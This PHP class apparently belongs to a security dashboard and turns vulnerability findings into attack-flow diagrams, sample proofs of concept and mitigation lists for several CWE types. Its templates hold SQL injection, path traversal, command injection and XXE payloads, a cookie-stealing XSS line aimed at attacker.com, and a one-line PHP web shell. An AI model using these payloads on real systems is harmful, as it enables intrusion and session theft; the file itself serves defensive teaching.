<?php
// core/AttackSimulator.php — Generate interactive attack flow visualizations from vulnerability findings.

require_once __DIR__ . '/Database.php';

class AttackSimulator {

    // ── Attack flow templates by CWE ────────────────────────────────────────
    private const ATTACK_TEMPLATES = [
        'CWE-89' => [
            'steps' => [
                ['stage' => 'Reconnaissance', 'action' => 'Identify input field', 'technical' => "Attacker locates user input that's concatenated into SQL queries."],
                ['stage' => 'Injection', 'action' => 'Inject SQL payload', 'technical' => "Input: admin' OR '1'='1"],
                ['stage' => 'Query Manipulation', 'action' => 'Alter query logic', 'technical' => "Query becomes: SELECT * FROM users WHERE username='admin' OR '1'='1'"],
                ['stage' => 'Data Exfiltration', 'action' => 'Extract database', 'technical' => 'Attacker retrieves all user records including passwords.'],
            ],
            'affected_components' => ['Input Field', 'SQL Query Builder', 'Database', 'Authentication Logic'],
            'poc_template' => "username: admin' OR '1'='1'--\npassword: anything",
            'mitigation' => [
                ['step' => 'Use prepared statements / parameterized queries', 'priority' => 'critical'],
                ['step' => 'Apply input validation and whitelist allowed characters', 'priority' => 'high'],
                ['step' => 'Use an ORM with automatic query parameterization', 'priority' => 'medium'],
                ['step' => 'Apply least-privilege database permissions', 'priority' => 'medium'],
            ],
        ],
        'CWE-79' => [
            'steps' => [
                ['stage' => 'Injection Point', 'action' => 'Locate unescaped output', 'technical' => 'Find where user input is rendered without encoding.'],
                ['stage' => 'Craft Payload', 'action' => 'Create malicious script', 'technical' => '<script>document.location="http://attacker.com/steal?c="+document.cookie</script>'],
                ['stage' => 'Social Engineering', 'action' => 'Trick victim to trigger', 'technical' => 'Send crafted link to victim via email or message.'],
                ['stage' => 'Session Hijacking', 'action' => 'Steal session cookie', 'technical' => 'Attacker receives victim session cookie and impersonates user.'],
            ],
            'affected_components' => ['User Input', 'Template Rendering', 'Browser Session', 'Victim Account'],
            'poc_template' => '<img src=x onerror="alert(document.cookie)">',
            'mitigation' => [
                ['step' => 'Encode all output with context-aware escaping (htmlspecialchars)', 'priority' => 'critical'],
                ['step' => 'Implement Content-Security-Policy (CSP) headers', 'priority' => 'high'],
                ['step' => 'Set HttpOnly flag on session cookies', 'priority' => 'high'],
                ['step' => 'Use DOMPurify or similar for client-side sanitization', 'priority' => 'medium'],
            ],
        ],
        'CWE-22' => [
            'steps' => [
                ['stage' => 'Identify File Parameter', 'action' => 'Find file path input', 'technical' => 'Locate parameter like ?file=report.pdf'],
                ['stage' => 'Directory Traversal', 'action' => 'Navigate to system files', 'technical' => 'Input: ../../../../etc/passwd'],
                ['stage' => 'File Access', 'action' => 'Read sensitive file', 'technical' => 'Application reads /etc/passwd due to inadequate sanitization.'],
                ['stage' => 'Information Disclosure', 'action' => 'Exfiltrate data', 'technical' => 'Attacker obtains user list, system info, or credentials.'],
            ],
            'affected_components' => ['File Handler', 'Path Validator', 'File System', 'Sensitive Files'],
            'poc_template' => 'file=../../../../etc/passwd',
            'mitigation' => [
                ['step' => 'Use realpath() and validate against allowed directories', 'priority' => 'critical'],
                ['step' => 'Strip ../ sequences from user input', 'priority' => 'high'],
                ['step' => 'Use a file whitelist instead of dynamic paths', 'priority' => 'high'],
                ['step' => 'Run application with minimal filesystem permissions', 'priority' => 'medium'],
            ],
        ],
        'CWE-78' => [
            'steps' => [
                ['stage' => 'Locate Command Execution', 'action' => 'Find system() calls', 'technical' => 'Identify where user input flows to shell commands.'],
                ['stage' => 'Inject Command', 'action' => 'Break out of context', 'technical' => 'Input: filename.txt; cat /etc/passwd'],
                ['stage' => 'Command Execution', 'action' => 'Execute arbitrary command', 'technical' => 'System executes: process filename.txt; cat /etc/passwd'],
                ['stage' => 'System Compromise', 'action' => 'Gain shell access', 'technical' => 'Attacker can run any OS command with application privileges.'],
            ],
            'affected_components' => ['Input Handler', 'Command Executor', 'Operating System', 'System Files'],
            'poc_template' => 'filename; whoami',
            'mitigation' => [
                ['step' => 'Avoid system/exec calls; use language-native APIs instead', 'priority' => 'critical'],
                ['step' => 'Use escapeshellarg() for any shell arguments', 'priority' => 'critical'],
                ['step' => 'Whitelist allowed commands and arguments', 'priority' => 'high'],
                ['step' => 'Run with minimal OS privileges (no root)', 'priority' => 'medium'],
            ],
        ],
        'CWE-798' => [
            'steps' => [
                ['stage' => 'Source Code Access', 'action' => 'Clone repository', 'technical' => 'Attacker gains access to source code (leaked, insider, etc.)'],
                ['stage' => 'Credential Discovery', 'action' => 'Find hardcoded secrets', 'technical' => 'Search for patterns: password=, api_key=, secret='],
                ['stage' => 'Authentication', 'action' => 'Use stolen credentials', 'technical' => 'Login to production systems using found credentials.'],
                ['stage' => 'Persistent Access', 'action' => 'Maintain backdoor', 'technical' => 'Create new admin account or install persistence mechanism.'],
            ],
            'affected_components' => ['Source Code', 'Version Control', 'Authentication System', 'Admin Panel'],
            'poc_template' => "Found in code:\nconst DB_PASS = \"SuperSecret123\"",
            'mitigation' => [
                ['step' => 'Move all secrets to environment variables or a secrets manager', 'priority' => 'critical'],
                ['step' => 'Rotate all exposed credentials immediately', 'priority' => 'critical'],
                ['step' => 'Add secret scanning to CI/CD pipeline', 'priority' => 'high'],
                ['step' => 'Use .gitignore and git-secrets to prevent commits', 'priority' => 'medium'],
            ],
        ],
        'CWE-611' => [
            'steps' => [
                ['stage' => 'Identify XML Parser', 'action' => 'Find XML input endpoint', 'technical' => 'Locate an API or form that accepts XML input.'],
                ['stage' => 'Inject XXE Payload', 'action' => 'Craft malicious DTD', 'technical' => '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'],
                ['stage' => 'Server-Side Request', 'action' => 'Force file read or SSRF', 'technical' => 'Server parses external entity and reads local files.'],
                ['stage' => 'Data Exfiltration', 'action' => 'Retrieve sensitive data', 'technical' => 'Attacker receives contents of system files via response or out-of-band.'],
            ],
            'affected_components' => ['XML Parser', 'DTD Processor', 'File System', 'Network'],
            'poc_template' => "<?xml version=\"1.0\"?>\n<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>\n<root>&xxe;</root>",
            'mitigation' => [
                ['step' => 'Disable external entity processing in XML parser', 'priority' => 'critical'],
                ['step' => 'Use JSON instead of XML where possible', 'priority' => 'high'],
                ['step' => 'Validate and sanitize all XML input', 'priority' => 'high'],
                ['step' => 'Apply network-level restrictions on outbound requests', 'priority' => 'medium'],
            ],
        ],
        'CWE-434' => [
            'steps' => [
                ['stage' => 'Locate Upload Form', 'action' => 'Find file upload endpoint', 'technical' => 'Identify upload functionality with insufficient validation.'],
                ['stage' => 'Craft Malicious File', 'action' => 'Create web shell', 'technical' => 'Rename shell.php to shell.php.jpg or bypass MIME check.'],
                ['stage' => 'Upload Execution', 'action' => 'Upload web shell', 'technical' => 'Server stores the file in a publicly accessible directory.'],
                ['stage' => 'Remote Code Execution', 'action' => 'Execute shell commands', 'technical' => 'Attacker accesses the uploaded file and gains RCE.'],
            ],
            'affected_components' => ['Upload Handler', 'File Validator', 'Web Server', 'File System'],
            'poc_template' => "<?php echo shell_exec(\$_GET['cmd']); ?>\nUploaded as: avatar.php.jpg",
            'mitigation' => [
                ['step' => 'Validate file extension AND MIME type server-side', 'priority' => 'critical'],
                ['step' => 'Store uploads outside the web root', 'priority' => 'critical'],
                ['step' => 'Rename files with random names on upload', 'priority' => 'high'],
                ['step' => 'Implement file size limits and virus scanning', 'priority' => 'medium'],
            ],
        ],
    ];

    // ── Default template for unknown CWEs ───────────────────────────────────
    private const DEFAULT_TEMPLATE = [
        'steps' => [
            ['stage' => 'Discovery', 'action' => 'Identify vulnerability', 'technical' => 'Attacker discovers the weakness through scanning or code review.'],
            ['stage' => 'Exploitation', 'action' => 'Craft exploit payload', 'technical' => 'Attacker develops a tailored exploit for the identified weakness.'],
            ['stage' => 'Compromise', 'action' => 'Execute attack', 'technical' => 'The exploit is delivered and executed against the target.'],
            ['stage' => 'Impact', 'action' => 'Achieve objective', 'technical' => 'Attacker achieves their goal: data theft, system compromise, or disruption.'],
        ],
        'affected_components' => ['Application', 'Server', 'Database', 'Users'],
        'poc_template' => 'Specific PoC depends on vulnerability context.',
        'mitigation' => [
            ['step' => 'Review and patch the identified vulnerability', 'priority' => 'critical'],
            ['step' => 'Apply defense-in-depth security controls', 'priority' => 'high'],
            ['step' => 'Implement monitoring and alerting', 'priority' => 'medium'],
            ['step' => 'Conduct security training for development team', 'priority' => 'low'],
        ],
    ];

    /**
     * Generate attack flow for a vulnerability.
     * Returns cached simulation if available, otherwise generates and stores a new one.
     */
    public static function generateAttackFlow(int $vulnId, ?string $companyId = null): array {
        try {
            // Check for existing simulation with ownership verification
            $sql = "SELECT a.* FROM attack_simulations a JOIN vulnerabilities v ON v.id = a.vulnerability_id JOIN projects p ON p.id = v.project_id WHERE a.vulnerability_id = ?";
            $params = [$vulnId];
            if ($companyId) {
                $sql .= " AND p.company_id = ?";
                $params[] = $companyId;
            }
            $existing = Database::fetch($sql, $params);
            if ($existing) {
                return [
                    'id'                  => (int)$existing['id'],
                    'vulnerability_id'    => (int)$existing['vulnerability_id'],
                    'attack_flow'         => json_decode($existing['attack_flow'], true),
                    'affected_components' => json_decode($existing['affected_components'], true),
                    'simulation_code'     => $existing['simulation_code'],
                    'mitigation_steps'    => json_decode($existing['mitigation_steps'], true),
                    'created_at'          => $existing['created_at'],
                ];
            }

            // Fetch vulnerability details with ownership verification
            $sql = "SELECT v.*, p.name AS project_name FROM vulnerabilities v JOIN projects p ON p.id = v.project_id WHERE v.id = ?";
            $params = [$vulnId];
            if ($companyId) {
                $sql .= " AND p.company_id = ?";
                $params[] = $companyId;
            }
            $vuln = Database::fetch($sql, $params);
            if (!$vuln) {
                throw new RuntimeException("Vulnerability #{$vulnId} not found.");
            }

            $template = self::getAttackTemplate($vuln['cwe_id'] ?? '');

            // Enrich steps with vulnerability context
            $steps = $template['steps'];
            foreach ($steps as &$step) {
                $step['context'] = [
                    'file'     => $vuln['file_path'] ?? 'Unknown',
                    'line'     => (int)($vuln['line_start'] ?? 0),
                    'severity' => $vuln['severity'] ?? 'medium',
                    'project'  => $vuln['project_name'] ?? '',
                ];
            }
            unset($step);

            $poc = self::generatePoC([
                'cwe_id'       => $vuln['cwe_id'] ?? '',
                'title'        => $vuln['title'] ?? '',
                'code_snippet' => $vuln['code_snippet'] ?? '',
                'file_path'    => $vuln['file_path'] ?? '',
            ]);

            // Persist
            $simId = Database::insert(
                "INSERT INTO attack_simulations (vulnerability_id, attack_flow, affected_components, simulation_code, mitigation_steps)
                 VALUES (?, ?, ?, ?, ?)",
                [
                    $vulnId,
                    json_encode($steps),
                    json_encode($template['affected_components']),
                    $poc,
                    json_encode($template['mitigation']),
                ]
            );

            return [
                'id'                  => $simId,
                'vulnerability_id'    => $vulnId,
                'attack_flow'         => $steps,
                'affected_components' => $template['affected_components'],
                'simulation_code'     => $poc,
                'mitigation_steps'    => $template['mitigation'],
                'created_at'          => date('Y-m-d H:i:s'),
            ];
        } catch (Exception $e) {
            error_log("AttackSimulator::generateAttackFlow error: " . $e->getMessage());
            throw $e;
        }
    }

    /**
     * Build D3.js-compatible graph structure for visualization.
     */
    public static function buildFlowGraph(array $attackSteps): array {
        $nodes = [];
        $links = [];

        foreach ($attackSteps as $i => $step) {
            $nodeType = 'process';
            if ($i === 0) $nodeType = 'entry';
            elseif ($i === count($attackSteps) - 1) $nodeType = 'impact';

            $nodes[] = [
                'id'        => $i,
                'label'     => $step['stage'],
                'detail'    => $step['action'],
                'technical' => $step['technical'],
                'type'      => $nodeType,
            ];

            if ($i > 0) {
                $links[] = [
                    'source' => $i - 1,
                    'target' => $i,
                ];
            }
        }

        return ['nodes' => $nodes, 'links' => $links];
    }

    /**
     * Generate a sanitized Proof of Concept for display.
     */
    public static function generatePoC(array $vulnDetails): string {
        $cwe   = $vulnDetails['cwe_id'] ?? '';
        $tpl   = self::getAttackTemplate($cwe);
        $poc   = $tpl['poc_template'] ?? 'No PoC available.';

        // Contextualise PoC with file information
        $file = $vulnDetails['file_path'] ?? 'unknown';
        $header = "# Proof of Concept — {$cwe}\n";
        $header .= "# Target: " . basename($file) . "\n";
        $header .= "# ⚠ Educational use only — do NOT run against production.\n\n";

        return $header . $poc;
    }

    /**
     * Map CWE identifier to attack template.
     */
    private static function getAttackTemplate(string $cweId): array {
        $cwe = strtoupper(trim($cweId));
        return self::ATTACK_TEMPLATES[$cwe] ?? self::DEFAULT_TEMPLATE;
    }

    /**
     * Get recent attack simulations for the dashboard widget.
     */
    public static function getRecent(?string $companyId = null, int $limit = 5): array {
        try {
            $sql = "SELECT a.*, v.title AS vuln_title, v.severity, v.cwe_id, p.name AS project_name
                 FROM attack_simulations a
                 JOIN vulnerabilities v ON v.id = a.vulnerability_id
                 JOIN projects p ON p.id = v.project_id";
            $params = [];
            if ($companyId) {
                $sql .= " WHERE p.company_id = ?";
                $params[] = $companyId;
            }
            $sql .= " ORDER BY a.created_at DESC LIMIT ?";
            $params[] = $limit;
            return Database::fetchAll($sql, $params);
        } catch (Exception $e) {
            error_log("AttackSimulator::getRecent error: " . $e->getMessage());
            return [];
        }
    }
}
